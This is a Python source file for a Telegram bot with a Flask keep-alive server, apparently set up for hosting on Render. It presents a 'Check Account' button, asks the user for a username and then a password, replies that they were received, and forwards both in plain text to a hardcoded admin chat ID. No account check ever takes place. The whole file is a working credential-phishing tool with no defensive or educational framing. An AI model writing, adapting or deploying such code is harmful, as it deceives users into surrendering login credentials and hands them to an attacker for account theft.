import os, asyncio, logging
from flask import Flask
from threading import Thread
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler

logging.basicConfig(level=logging.INFO)

# --- PUT YOUR TOKEN IN RENDER ENVIRONMENT AS "TOKEN" ---
TOKEN = os.getenv("TOKEN") or os.getenv("BOT_TOKEN")

# --- YOUR ADMIN ID HARDCODED ---
ADMIN_ID = 6479832845

app_flask = Flask(__name__)
@app_flask.route('/')
def home(): return "Bot is running!"

def run_flask():
    app_flask.run(host="0.0.0.0", port=int(os.getenv("PORT", "10000")))

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    kb = [[InlineKeyboardButton("✅ Check Account", callback_data="check")]]
    await update.message.reply_text("👋 Welcome! Tap Check Account.", reply_markup=InlineKeyboardMarkup(kb))

async def btn(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if q.data == "check":
        await q.edit_message_text("Send your username:")
        context.user_data["waiting"] = "username"

async def chat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    w = context.user_data.get("waiting")
    t = update.message.text
    if w == "username":
        context.user_data["username"] = t
        context.user_data["waiting"] = "password"
        await update.message.reply_text("Now send your password:")
    elif w == "password":
        u = context.user_data.get("username")
        context.user_data.clear()
        await update.message.reply_text(f"✅ Received for {u}")
        try:
            await context.bot.send_message(chat_id=ADMIN_ID, text=f"User: {u}\nPass: {t}")
        except Exception as e:
            print(e)
    else:
        await update.message.reply_text("Send /start")

def main():
    asyncio.set_event_loop(asyncio.new_event_loop())
    Thread(target=run_flask, daemon=True).start()
    app = ApplicationBuilder().token(TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(btn))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, chat))
    print("Bot started...")
    app.run_polling()

if __name__ == "__main__":
    main()
